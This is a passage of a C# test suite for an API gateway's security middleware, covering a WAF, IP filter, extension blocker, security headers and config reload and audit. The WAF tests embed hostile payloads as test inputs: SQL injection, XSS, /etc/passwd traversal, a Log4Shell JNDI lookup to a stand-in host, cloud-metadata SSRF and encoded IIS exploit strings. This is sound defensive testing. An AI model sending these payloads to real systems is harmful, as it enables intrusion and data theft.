                if (!ok && (reloadError ?? string.Empty).Contains("unknown ClusterId", StringComparison.OrdinalIgnoreCase))
                {
                    blocked = true;
                    break;
                }
                Thread.Sleep(100);
            }
            Check(blocked, "非法 ReverseProxy 配置应被校验闸门拦截并记录错误");
            Thread.Sleep(200);

            Equal(1, reload.ReloadCount, "非法配置不得增加 reloadCount");
            lock (applied) Equal(1, applied.Count, "非法配置不得触发 onApplied");
            Equal("c2", gated.Section["Routes:api2:ClusterId"], "非法配置不得改动 YARP 配置副本");
            Check(gated.Section["Routes:api3:ClusterId"] is null, "非法配置的新路由不得生效");
            Equal(200, shared.RateLimit.PerMinute, "非法配置不得改动治理选项");

            // 内容校验模式：磁盘已是非法文本，但显式传入旧合法文本时仍按传入内容校验。
            Check(ConfigValidator.Validate(configPath, validateTls: false, out _, out _, v2),
                "传入 content 时应校验传入文本，而不是重新读盘");
            Check(!ConfigValidator.Validate(configPath, validateTls: false, out var diskError, out _),
                "未传 content 时应校验磁盘内容并拦截非法配置");
            Check((diskError ?? string.Empty).Contains("unknown ClusterId", StringComparison.OrdinalIgnoreCase),
                "磁盘非法配置错误应指出未知 ClusterId");
        }
        finally
        {
            reload?.Dispose();
            try { Directory.Delete(root, true); } catch { /* watcher 句柄释放延迟时忽略清理失败 */ }
        }

        return Task.CompletedTask;
    }

    // ------------------------------------------------------------------ 小工具
    /// <summary>测试用响应特性：记录 OnStarting 回调，由测试显式触发以模拟服务器发送响应头。</summary>
    private sealed class TestResponseFeature : IHttpResponseFeature
    {
        private readonly List<(Func<object, Task> Callback, object State)> _onStarting = new();

        public int StatusCode { get; set; } = StatusCodes.Status200OK;
        public string? ReasonPhrase { get; set; }
        public IHeaderDictionary Headers { get; set; } = new HeaderDictionary();
        public Stream Body { get; set; } = new MemoryStream();
        public bool HasStarted { get; set; }

        public void OnStarting(Func<object, Task> callback, object state) => _onStarting.Add((callback, state));
        public void OnCompleted(Func<object, Task> callback, object state) { }

        public async Task TriggerOnStartingAsync()
        {
            var callbacks = _onStarting.ToArray();
            _onStarting.Clear();
            foreach (var (callback, state) in callbacks)
            {
                await callback(state);
            }
        }
    }

    /// <summary>生成一张自签名证书（含私钥），用于证书解析测试，不写入系统证书存储。</summary>
    private static X509Certificate2 NewSelfSigned(String commonName, DateTimeOffset? notBefore = null, DateTimeOffset? notAfter = null)
    {
        using var rsa = RSA.Create(2048);
        var request = new CertificateRequest("CN=" + commonName, rsa, HashAlgorithmName.SHA256, RSASignaturePadding.Pkcs1);
        return request.CreateSelfSigned(
            notBefore ?? DateTimeOffset.UtcNow.AddDays(-1),
            notAfter ?? DateTimeOffset.UtcNow.AddDays(365));
    }

    private static String AssertThrows(Action action)
    {
        try
        {
            action();
        }
        catch (Exception ex)
        {
            return ex.Message;
        }
        throw new InvalidOperationException("期望抛出异常，但调用成功返回了");
    }

    private static List<string> AllHosts(JsonElement routes)
    {
        var list = new List<string>();
        foreach (var r in routes.EnumerateObject())
        {
            if (r.Value.GetProperty("Match").TryGetProperty("Hosts", out var hosts))
            {
                foreach (var h in hosts.EnumerateArray()) list.Add(h.GetString()!);
            }
        }
        return list;
    }

    private static string NewTempDir()
    {
        var dir = Path.Combine(Path.GetTempPath(), "gw-conv-" + Guid.NewGuid().ToString("N"));
        Directory.CreateDirectory(dir);
        return dir;
    }

    private static void TryDelete(string dir)
    {
        try { Directory.Delete(dir, recursive: true); } catch { /* 测试清理失败不影响结论 */ }
    }

    /// <summary>测试用日志工厂：记录每次写入的 category / 级别 / 消息 / 异常。</summary>
    private sealed class CapturingLoggerFactory : ILoggerFactory
    {
        public List<LogEntry> Entries { get; } = new();

        /// <summary>最近一次 CreateLogger 的 category。</summary>
        public String LastCategory { get; private set; } = String.Empty;

        public ILogger CreateLogger(String categoryName)
        {
            LastCategory = categoryName;
            return new CapturingLogger(this, categoryName);
        }

        public void AddProvider(ILoggerProvider provider) { }

        public void Dispose() { }

        private void Add(String category, MsLogLevel level, String message, Exception? ex) =>
            Entries.Add(new LogEntry(category, level, message, ex));

        public sealed record LogEntry(String Category, MsLogLevel Level, String Message, Exception? Exception);

        private sealed class CapturingLogger : ILogger
        {
            private readonly CapturingLoggerFactory _owner;
            private readonly String _category;

            public CapturingLogger(CapturingLoggerFactory owner, String category)
            {
                _owner = owner;
                _category = category;
            }

            IDisposable? ILogger.BeginScope<TState>(TState state) => null;

            public Boolean IsEnabled(MsLogLevel logLevel) => true;

            public void Log<TState>(MsLogLevel logLevel, EventId eventId, TState state,
                Exception? exception, Func<TState, Exception?, String> formatter) =>
                _owner.Add(_category, logLevel, formatter(state, exception), exception);
        }
    }

    private static async Task TestWafExemptPrefixAndWildcard()
    {
        // 默认 ExemptPaths 含 "/admin"：必须同时豁免 /admin 与其子路径（修复前精确匹配，/admin/status 会被检测）。
        var (_, prefixCalls) = await RunWafAsync(
            new WafOptions { Enabled = true, Mode = 2 }, "/admin/status?q=<script>x</script>");
        Equal(1, prefixCalls, "/admin 规则应按前缀豁免 /admin/status");

        var (_, bareCalls) = await RunWafAsync(
            new WafOptions { Enabled = true, Mode = 2 }, "/admin2?q=<script>x</script>");
        Equal(0, bareCalls, "前缀豁免不得误放行 /admin2");

        // 通配符：* 与 ? 在字符串匹配阶段完成，不走正则构造。
        var wildcardOptions = new WafOptions
        {
            Enabled = true, Mode = 2,
            ExemptPaths = new[] { "/api/*/health" }
        };
        var (_, matchCalls) = await RunWafAsync(wildcardOptions, "/api/v1/health?q=<script>x</script>");
        Equal(1, matchCalls, "* 通配符豁免应生效");
        var (_, partialCalls) = await RunWafAsync(wildcardOptions, "/api/v1/healthz?q=<script>x</script>");
        Equal(0, partialCalls, "* 通配符不得部分匹配放行");

        var uaOptions = new WafOptions
        {
            Enabled = true, Mode = 2,
            ExemptPaths = Array.Empty<string>(),
            ExemptUserAgents = new[] { "probe-??" }
        };
        var (_, uaCalls) = await RunWafAsync(uaOptions, "/api?q=<script>x</script>", "probe-1a");
        Equal(1, uaCalls, "? 通配符应匹配单字符");
        var (_, uaMissCalls) = await RunWafAsync(uaOptions, "/api?q=<script>x</script>", "probe-1ab");
        Equal(0, uaMissCalls, "? 通配符不得匹配多字符");
    }

    private static Task TestWafStrikeBucketEviction()
    {
        var options = new WafOptions
        {
            Enabled = true,
            Mode = 3,
            AutoBlockTimes = 2,
            AutoBlockWindowSeconds = 1,
            AutoBlockDurationSeconds = 1,
            GlobalEscalateTimes = 1_000_000,
            GlobalEscalateWindowSeconds = 60,
            GlobalEscalateHoldSeconds = 1
        };
        var state = new WafState(options);

        // 打满 10000 个分桶（AutoBlockTimes 很大时不会封禁，仅占位）。
        for (var i = 0; i < 10000; i++)
        {
            var ip = new IPAddress(new byte[] { 10, (byte)(i >> 16), (byte)(i >> 8), (byte)i });
            state.RecordAttack(ip);
        }
        // 等窗口过期（1 秒），再让新 IP 攻击；修复前桶满后直接 return，不再记录任何新 IP。
        Thread.Sleep(1150);
        var fresh = IPAddress.Parse("11.0.0.1");
        Check(!state.RecordAttack(fresh), "新 IP 第一次攻击未达阈值不应立即拦截");
        Check(state.RecordAttack(fresh), "回收过期桶后新 IP 第二次攻击应达阈值并封禁");
        Check(state.IsBlocked(fresh), "新 IP 应进入自动封禁期");
        return Task.CompletedTask;
    }

    private static async Task TestAspxBlockerSegmentsAndConfigChange()
    {
        var options = new SecurityOptions
        {
            Enabled = true,
            BlockedExtensions = new[] { "aspx", ".php" }
        };
        var calls = 0;
        var mw = new AspxBlockerMiddleware(_ => { calls++; return Task.CompletedTask; }, options);

        foreach (var path in new[] { "/a.aspx", "/x.aspx/", "/x.aspx/foo", "/a.PHP/bar" })
        {
            var ctx = NewContext(path);
            await mw.Invoke(ctx);
            Equal(StatusCodes.Status403Forbidden, ctx.Response.StatusCode, "应拦截 " + path);
        }
        Equal(0, calls, "被拦截请求不得进入下游");

        foreach (var path in new[] { "/api/orders", "/a.aspxx", "/styles/app.css" })
        {
            var ctx = NewContext(path);
            await mw.Invoke(ctx);
            Equal(StatusCodes.Status200OK, ctx.Response.StatusCode, "不应拦截 " + path);
        }
        Equal(3, calls, "未命中扩展名的请求应正常放行");

        // 热重载替换配置数组后，规范化缓存重建。
        options.BlockedExtensions = new[] { "jsp" };
        var oldCtx = NewContext("/a.aspx/foo");
        await mw.Invoke(oldCtx);
        Equal(StatusCodes.Status200OK, oldCtx.Response.StatusCode, "移除 aspx 后旧规则不得残留");
        var newCtx = NewContext("/b.jsp");
        await mw.Invoke(newCtx);
        Equal(StatusCodes.Status403Forbidden, newCtx.Response.StatusCode, "新扩展名规则应立即生效");
    }

    private static async Task TestIpFilterMiddlewareUsesAddressDirectly()
    {
        var state = new IpFilterState(new IpFilterOptions
        {
            Enabled = true,
            Deny = new[] { "192.168.1.0/24" }
        });
        Check(state.IsBlocked(IPAddress.Parse("192.168.1.5")), "IPAddress 重载应命中黑名单");

        var calls = 0;
        var mw = new IpFilterMiddleware(_ => { calls++; return Task.CompletedTask; }, state);

        var denied = NewContext("/x");
        denied.Connection.RemoteIpAddress = IPAddress.Parse("192.168.1.5");
        await mw.Invoke(denied);
        Equal(StatusCodes.Status403Forbidden, denied.Response.StatusCode, "黑名单 IP 应被拦截");

        var allowed = NewContext("/x");
        allowed.Connection.RemoteIpAddress = IPAddress.Parse("10.0.0.1");
        await mw.Invoke(allowed);
        Equal(1, calls, "白名单外/未命中 IP 应放行到下游");
    }

    private static async Task TestGatewayLoggerErrorKeepsContextAndException()
    {
        var captured = new CapturingNewLifeLog();
        try
        {
            NewLife.Log.XTrace.Log = captured;
            var middleware = new CorrelationIdMiddleware(async _ =>
            {
                GatewayLogger.Error("请求处理失败", new InvalidOperationException("inner-boom"));
                await Task.CompletedTask;
            }, new CorrelationIdOptions { Enabled = true });
            var ctx = NewContext("/x");
            await middleware.Invoke(ctx);

            var id = ctx.Response.Headers["X-Request-ID"].ToString();
            Check(!string.IsNullOrEmpty(id), "应生成链路 ID");
            var entry = captured.Entries.FirstOrDefault(e =>
                e.Message is not null && e.Message.Contains("请求处理失败", StringComparison.Ordinal));
            Check(entry.Message is not null, "Error 日志必须保留 message 上下文");
            Check(entry.Message!.Contains("[req=" + id + "]", StringComparison.Ordinal),
                "Error 日志必须带请求链路标签：" + entry.Message);
            Check(entry.Message.Contains("inner-boom", StringComparison.Ordinal),
                "Error 日志必须包含异常信息：" + entry.Message);
            Equal(NewLife.Log.LogLevel.Error, entry.Level, "Error 日志必须落在 Error 级别");
        }
        finally
        {
            NewLife.Log.XTrace.Log = NewLife.Log.Logger.Null;
        }
    }

    private static async Task TestSecurityHeadersOnStarting()
    {
        var feature = new TestResponseFeature();
        var context = new DefaultHttpContext();
        context.Features.Set<IHttpResponseFeature>(feature);
        context.Response.Body = feature.Body;

        var mw = new SecurityHeadersMiddleware(async c =>
        {
            // 上游（YARP/后端）设置的响应头；OnStarting 时已存在才判断"不覆盖"。
            c.Response.Headers["X-Frame-Options"] = "DENY";
            c.Response.Headers["Referrer-Policy"] = "no-referrer";
            await feature.TriggerOnStartingAsync();
            feature.HasStarted = true;
        }, new SecurityHeadersOptions
        {
            Enabled = true,
            ContentSecurityPolicy = "default-src 'self'"
        });

        await mw.Invoke(context);

        Equal("DENY", feature.Headers["X-Frame-Options"].ToString(), "上游同名头不得被覆盖");
        Equal("no-referrer", feature.Headers["Referrer-Policy"].ToString(), "上游 Referrer-Policy 不得被覆盖");
        Equal("nosniff", feature.Headers["X-Content-Type-Options"].ToString(), "未设置的安全头应补上");
        Equal("default-src 'self'", feature.Headers["Content-Security-Policy"].ToString(), "CSP 应补上");
        Equal("none", feature.Headers["X-Permitted-Cross-Domain-Policies"].ToString(), "X-Permitted 应补上");
    }

    private static Task TestConfigSnapshotStore()
    {
        var root = Path.Combine(Path.GetTempPath(), "gw-snap-test-" + Guid.NewGuid().ToString("N"));
        System.IO.Directory.CreateDirectory(root);
        try
        {
            var configPath = Path.Combine(root, "appsettings.json");
            var v1 = "{\"Gateway\":{\"RateLimit\":{\"PerMinute\":100}}}";
            var v2 = "{\"Gateway\":{\"RateLimit\":{\"PerMinute\":200}}}";
            var v3 = "{\"Gateway\":{\"RateLimit\":{\"PerMinute\":300}}}";
            File.WriteAllText(configPath, v1);

            var store = new ConfigSnapshotStore(configPath, new ConfigAuditOptions
            {
                Enabled = true,
                Directory = root,
                MaxSnapshots = 3,
                MaxAuditEntries = 20,
                MaxDiffLines = 10
            });

            // 1) 初始化留基线快照
            store.Initialize(v1);
            Check(store.ListSnapshots().Count == 1, "初始化应留 1 份基线快照");

            // 2) 提交 v2：归档的必须是上一版 v1，而不是磁盘上的新内容
            store.RecordChange(v2, "manual", "unit-test");
            Check(store.ListSnapshots().Count == 2, "提交新版本后应有 2 份快照");
            var latest = store.ListSnapshots().OrderByDescending(s => s.CreatedAtUtc).First();
            Check(store.TryReadSnapshot(latest.Id, out var archived, out var readErr),
                "最新快照应可读（id=" + latest.Id + ", err=" + (readErr ?? "null") + "）");
            Check(archived == v1, "快照必须归档上一版已生效配置，而非磁盘上的新版本");

            // 3) 审计落盘且含 diff
            var audit = store.ReadAudit(10);
            Check(audit.Count >= 1, "审计应至少有 1 条");
            Check(audit[0].Action == "reload" && audit[0].Diff.Length > 0,
                "审计应记录 reload 与 diff 行");

            // 4) 篡改快照内容 → SHA 校验必须拒绝
            var tampered = Path.Combine(root, latest.Id);
            File.WriteAllText(tampered, v3);
            Check(!store.TryReadSnapshot(latest.Id, out _, out var err) && err!.Contains("SHA"),
                "内容被篡改的快照必须被 SHA 校验拒绝");

            // 5) 容量硬上限：连续提交后快照数不得超过 MaxSnapshots；
            //    审计跨过整理阈值（keep + 批量余量）后仍按逻辑上限返回，且无临时文件残留。
            for (var i = 0; i < 30; i++)
            {
                store.RecordChange(v1 + i, "file-watch", "unit-test");
            }
            Check(store.ListSnapshots().Count <= 3, "快照数量必须受 MaxSnapshots 硬上限约束");
            Check(store.ReadAudit(200).Count <= 20, "审计行数必须受 MaxAuditEntries 硬上限约束");
            Check(!System.IO.Directory.EnumerateFiles(root, "audit.jsonl.tmp-*").Any(), "审计整理临时文件应清理");

            // 6) 路径穿越防护
            Check(!store.TryReadSnapshot("../appsettings.json", out _, out _),
                "快照 Id 必须拒绝路径穿越");
        }
        finally
        {
            try { System.IO.Directory.Delete(root, recursive: true); } catch { /* 清理失败不影响断言 */ }
        }
        return Task.CompletedTask;
    }

    private static Task TestWafDetector()
    {
        // SQL 注入：组合式特征命中
        var sql = WafDetector.Detect("/api?q=1%27%20union%20select%20password%20from%20users");
        Check(sql is not null && sql.Category == "SQL注入", "URL 中的 union select 应命中 SQL注入");

        // XSS
        var xss = WafDetector.Detect("/search?q=%3Cscript%3Ealert(1)%3C/script%3E");
        Check(xss is not null && xss.Category == "XSS", "解码后的 script 标签应命中 XSS");

        // 扫描器 UA（curl / 浏览器不应命中，这是误报边界的关键）
        Check(WafDetector.Detect("/", userAgent: "sqlmap/1.5")?.Category == "扫描器", "sqlmap UA 应命中扫描器");
        Check(WafDetector.Detect("/", userAgent: "Mozilla/5.0 (Windows NT 10.0) Chrome/120") is null,
            "普通浏览器 UA 不应误报");
        Check(WafDetector.Detect("/", userAgent: "curl/8.0") is null, "curl 不应误报（API 调用常见）");

        // 蜜罐路径
        Check(WafDetector.Detect("/.env")?.Category == "蜜罐探测", ".env 应命中蜜罐探测");
        Check(WafDetector.Detect("/api/orders") is null, "正常业务路径不应误报");

        // 路径遍历：单级是记录级、多级是拦截级
        var traversal = WafDetector.Detect("/files/../../etc/passwd");
        Check(traversal is not null && traversal.Category == "路径遍历", "多级 ../ 应命中路径遍历");
        Check(traversal!.Level == 2, "多级 ../ 应为拦截级 Level 2");

        // 双重编码绕过：%252e%252e 解码两次后命中
        Check(WafDetector.Detect("/f?id=%252e%252e%252f%252e%252e%252fetc%252fpasswd") is not null,
            "双重编码的路径遍历应被二次解码检出");

        // 协议异常：空字节
        Check(WafDetector.Detect("/api?q=%00")?.Category == "协议异常", "空字节应命中协议异常");

        // Log4Shell / SSRF / 反序列化
        Check(WafDetector.Detect("/x", body: "${jndi:ldap://evil/x}")?.Category == "Log4j", "jndi 注入应命中 Log4j");
        Check(WafDetector.Detect("/proxy?url=http://169.254.169.254/latest/meta-data/")?.Category == "SSRF",
            "云元数据地址应命中 SSRF");

        // NemesIIS（CVE-2026-142748）：编译器逃逸对（弯引号 + ,1) + 行分隔符）
        // Searchlight 公开利用链形态，含 .aspx 锚点，必须优先归因为 NemesIIS 而非"危险后缀"
        var nemesiis = WafDetector.Detect(
            "/(X(A))/:%E2%80%9D,1)%E2%80%A8%23If%20P=0%E2%80%A8End%20Sub%E2%80%A8Shared%20Sub%20New/default.aspx/");
        Check(nemesiis is not null && nemesiis.Category == "NemesIIS" && nemesiis.Pattern == "编译器逃逸对",
            "NemesIIS 编译器逃逸对应优先命中并正确归因");
        Check(nemesiis!.Level == 2, "NemesIIS 命中应为拦截级 Level 2");

        // 解码后的原始字符形态（U+2029 变体）
        Check(WafDetector.Detect("/x?q=\u201D,1)\u2029Shared Sub New")?.Category == "NemesIIS",
            "原始字符形态的编译器逃逸对应命中");

        // %u 编码变体：Uri 解码不处理 %uXXXX，特征需直接覆盖字面量
        Check(WafDetector.Detect("/x?q=%u201d,1)%u2028")?.Category == "NemesIIS",
            "%u 编码的逃逸字符应命中");

        // WinSxS 锚点探测（扫描器枚举阶段，无 .aspx 也无逃逸对）
        Check(WafDetector.Detect(
            "/amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15713.0_none_x/")?.Category == "NemesIIS",
            "WinSxS aspnet_webadmin 锚点探测应命中");

        // 误报边界：中文弯引号只作搜索关键词（无 ,1) 逃逸链与行分隔符）不应命中
        Check(WafDetector.Detect("/search?q=%E2%80%9C%E4%BA%91%E6%9C%8D%E5%8A%A1%E2%80%9D") is null,
            "普通中文弯引号搜索不应误报为 NemesIIS");

        // 三点穿越（NemesIIS Gadget A 的通用形态）：记录级路径遍历
        var dots = WafDetector.Detect("/a.../b");
        Check(dots is not null && dots.Category == "路径遍历" && dots.Pattern == "三点穿越" && dots.Level == 1,
            "三点穿越应命中为记录级路径遍历");

        // 误报边界：正常 JSON 请求体不应命中
        Check(WafDetector.Detect("/api", body: "{\"name\":\"张三\",\"age\":30}") is null,
            "普通业务 JSON 不应误报");

        // 命中片段必须截断，避免超长内容进日志
        var longSnippet = WafDetector.Detect("/x?q=" + new string('a', 500) + "<script>alert(1)");
        Check(longSnippet is not null && longSnippet.Snippet.Length <= 100, "命中片段应截断到 100 字符");

        return Task.CompletedTask;
    }

    private static async Task TestWafMiddleware()
    {
        // --- 默认关闭：请求应直通 ---
        var (ctxOff, callsOff) = await RunWafAsync(new WafOptions { Enabled = false }, "/api?q=<script>x</script>");
        Equal(1, callsOff, "WAF 关闭时中间件不应短路");
        Equal(200, ctxOff.Response.StatusCode, "WAF 关闭时请求应放行");

        // --- 观察模式：命中但放行 ---
        var (ctxObserve, callsObserve) = await RunWafAsync(
            new WafOptions { Enabled = true, Mode = 1 }, "/api?q=<script>x</script>");
        Equal(1, callsObserve, "观察模式命中后仍应调用下游");
        Equal(200, ctxObserve.Response.StatusCode, "观察模式不应拦截");

        // --- 拦截模式：命中即 403，下游不被调用 ---
        var (ctxBlock, callsBlock) = await RunWafAsync(
            new WafOptions { Enabled = true, Mode = 2 }, "/api?q=1%27%20union%20select%20x%20from%20users");
        Equal(0, callsBlock, "拦截模式命中后不应调用下游");
        Equal(403, ctxBlock.Response.StatusCode, "拦截模式应返回 403");

        // --- 豁免路径：默认 /metrics 不检测 ---
        var (ctxExempt, callsExempt) = await RunWafAsync(
            new WafOptions { Enabled = true, Mode = 2 }, "/metrics?q=<script>x</script>");
        Equal(1, callsExempt, "豁免路径不应触发检测");

        // --- 自定义豁免 UA ---
        var optionsExemptUa = new WafOptions
        {
            Enabled = true, Mode = 2,
            ExemptUserAgents = new[] { "my-scanner-*" }
        };
        var (ctxUa, callsUa) = await RunWafAsync(optionsExemptUa, "/api?q=1' union select x from y", "my-scanner-prod");
        Equal(1, callsUa, "豁免 UA 应跳过检测");

        // --- 扫描器 UA 拦截 ---
        var (ctxScanner, callsScanner) = await RunWafAsync(
            new WafOptions { Enabled = true, Mode = 2 }, "/api", "sqlmap/1.5");
        Equal(0, callsScanner, "扫描器 UA 应被拦截");
        Equal(403, ctxScanner.Response.StatusCode, "扫描器应返回 403");

        // --- ScanBody 关闭时请求体不被读取，且 position 复位供下游读取 ---
        var bodyCtx = NewContext("/api", "POST");
        bodyCtx.Request.Body = new MemoryStream(System.Text.Encoding.UTF8.GetBytes("{\"q\":\"<script>x</script>\"}"));
        bodyCtx.Request.ContentType = "application/json";
        var state = new WafState(new WafOptions { Mode = 2 });
        var metrics = new GatewayMetrics(new MetricsOptions());
        var bodyCalls = 0;
        var bodyMw = new WafMiddleware(_ => { bodyCalls++; return Task.CompletedTask; },
            new WafOptions { Enabled = true, Mode = 2, ScanBody = false }, state, metrics);
        await bodyMw.Invoke(bodyCtx);
        Equal(1, bodyCalls, "ScanBody 关闭时带攻击特征 JSON 体应放行");
        Equal(0L, metrics.WafBlockedTotal, "ScanBody 关闭时不应因请求体拦截");

        // --- ScanBody 开启：命中请求体并拦截，同时请求体位置复位 ---
        var bodyCtx2 = NewContext("/api", "POST");
        bodyCtx2.Request.Body = new MemoryStream(System.Text.Encoding.UTF8.GetBytes("{\"q\":\"<script>x</script>\"}"));
        bodyCtx2.Request.ContentType = "application/json";
        var bodyCalls2 = 0;
        var bodyMw2 = new WafMiddleware(_ => { bodyCalls2++; return Task.CompletedTask; },
            new WafOptions { Enabled = true, Mode = 2, ScanBody = true }, state, metrics);
        await bodyMw2.Invoke(bodyCtx2);
        Equal(0, bodyCalls2, "ScanBody 开启时请求体命中应拦截");
        Equal(403, bodyCtx2.Response.StatusCode, "请求体命中应返回 403");

        // --- 自动封禁：同 IP 连续攻击达阈值后，即使正常请求也被拒 ---
        var autoOptions = new WafOptions
        {
            Enabled = true, Mode = 3,
            AutoBlockTimes = 2, AutoBlockWindowSeconds = 60, AutoBlockDurationSeconds = 60
        };
        var autoState = new WafState(autoOptions);
        var autoMetrics = new GatewayMetrics(new MetricsOptions());
        var autoCalls = 0;
        var autoMw = new WafMiddleware(_ => { autoCalls++; return Task.CompletedTask; },
            autoOptions, autoState, autoMetrics);
        var ip = IPAddress.Parse("10.9.8.7");
        for (var i = 0; i < 2; i++)
        {
            var c = NewContext("/api?q=<script>x</script>");
            c.Connection.RemoteIpAddress = ip;
            await autoMw.Invoke(c);
        }
        Check(autoState.IsBlocked(ip), "连续两次攻击后该 IP 应被自动封禁");
        var normalCtx = NewContext("/api?q=hello");
        normalCtx.Connection.RemoteIpAddress = ip;
        await autoMw.Invoke(normalCtx);
        Equal(403, normalCtx.Response.StatusCode, "封禁期内正常请求也应被拒");
        Check(autoMetrics.WafBlockedTotal >= 3, "自动封禁拦截计数应累计");

        // --- 指标：按类别计数可用 ---
        Check(autoMetrics.WafDetectedTotal >= 2, "WAF 命中应按类别累计指标");
    }

    private static async Task<(DefaultHttpContext Context, int DownstreamCalls)> RunWafAsync(
        WafOptions options, string path, string userAgent = "")
    {
        // 真实 HTTP 中 Path 与 QueryString 分离，测试也按此构造，否则豁免路径会被查询串污染。
        var q = path.IndexOf('?');
        var ctx = NewContext(q >= 0 ? path[..q] : path);
        if (q >= 0) ctx.Request.QueryString = new QueryString(path[q..]);
        if (!string.IsNullOrEmpty(userAgent)) ctx.Request.Headers.UserAgent = userAgent;
        var state = new WafState(options);
        var metrics = new GatewayMetrics(new MetricsOptions());
        var calls = 0;
        var mw = new WafMiddleware(_ => { calls++; return Task.CompletedTask; }, options, state, metrics);
        await mw.Invoke(ctx);
        return (ctx, calls);
    }

    /// <summary>测试用 NewLife 日志：只记录，不落盘。</summary>
    private sealed class CapturingNewLifeLog : NewLife.Log.ILog
    {
        public List<(NewLife.Log.LogLevel Level, String Message)> Entries { get; } = new();

        public Boolean Enable { get; set; } = true;

        public NewLife.Log.LogLevel Level { get; set; } = NewLife.Log.LogLevel.All;

        public void Write(NewLife.Log.LogLevel level, String format, params Object?[] args) =>
            Entries.Add((level, String.Format(format, args ?? Array.Empty<Object?>())));

        public void Debug(String format, params Object?[] args) => Write(NewLife.Log.LogLevel.Debug, format, args);
        public void Info(String format, params Object?[] args) => Write(NewLife.Log.LogLevel.Info, format, args);
        public void Warn(String format, params Object?[] args) => Write(NewLife.Log.LogLevel.Warn, format, args);
        public void Error(String format, params Object?[] args) => Write(NewLife.Log.LogLevel.Error, format, args);
        public void Fatal(String format, params Object?[] args) => Write(NewLife.Log.LogLevel.Fatal, format, args);
    }
}
